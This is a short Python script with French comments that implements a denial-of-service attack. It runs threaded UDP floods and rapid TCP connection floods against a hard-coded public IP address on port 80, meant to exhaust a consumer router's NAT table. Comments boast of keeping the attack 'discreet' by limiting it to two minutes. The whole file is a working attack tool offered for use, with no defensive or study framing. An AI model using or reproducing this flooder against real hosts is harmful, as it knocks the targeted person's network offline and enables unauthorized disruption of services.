import socket
import threading
import time
import random

# --- CONFIGURATION DISCRÈTE ---
TARGET_IP = "90.126.78.54"
TARGET_PORT = 80 # On cible le port 80 (web), mais ça passe souvent sur tout le NAT
PACKET_SIZE = 512
DURATION_SECONDS = 120 # Attaque pendant 2 minutes seulement (discret)
THREADS_COUNT = 10   # 10 threads suffisent pour faire suer une box grand public

def flood_udp():
    """Envoie des paquets UDP vides pour saturer le traitement"""
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    data = b"\x00" * PACKET_SIZE
    while True:
        try:
            sock.sendto(data, (TARGET_IP, TARGET_PORT))
        except:
            break
    sock.close()

def flood_tcp():
    """Ouvre et ferme des connexions TCP rapidement pour remplir la table NAT"""
    while True:
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        try:
            sock.connect((TARGET_IP, TARGET_PORT))
            sock.send(b"\x00")
            sock.close()
        except:
            break

# Lancement des tâches
threads = []
for _ in range(THREADS_COUNT):
    t_udp = threading.Thread(target=flood_udp)
    t_udp.start()
    threads.append(t_udp)
    
    t_tcp = threading.Thread(target=flood_tcp)
    t_tcp.start()
    threads.append(t_tcp)

# Attente de la fin
time.sleep(DURATION_SECONDS)
print("Tâche terminée.")
